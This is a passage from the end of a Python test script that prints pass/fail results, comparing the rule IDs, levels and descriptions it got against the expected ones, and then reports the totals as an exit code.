            print("  %s %-62s got %s/%s, want %s/%s" % ("pass" if ok else "FAIL", title[:62], r.get("rule_id"),
                                                        r.get("level"), want, level))
            if not ok:
                print("       %s %s" % (r.get("description") or r.get("error"), r.get("decoder") or ""))
                if description is not None and r.get("description") != description:
                    print("       want description: %s" % description)
    print("TOTAL: %d cases, %d failures" % (total, fails))
    return 1 if fails else 0


if __name__ == "__main__":
    sys.exit(main())
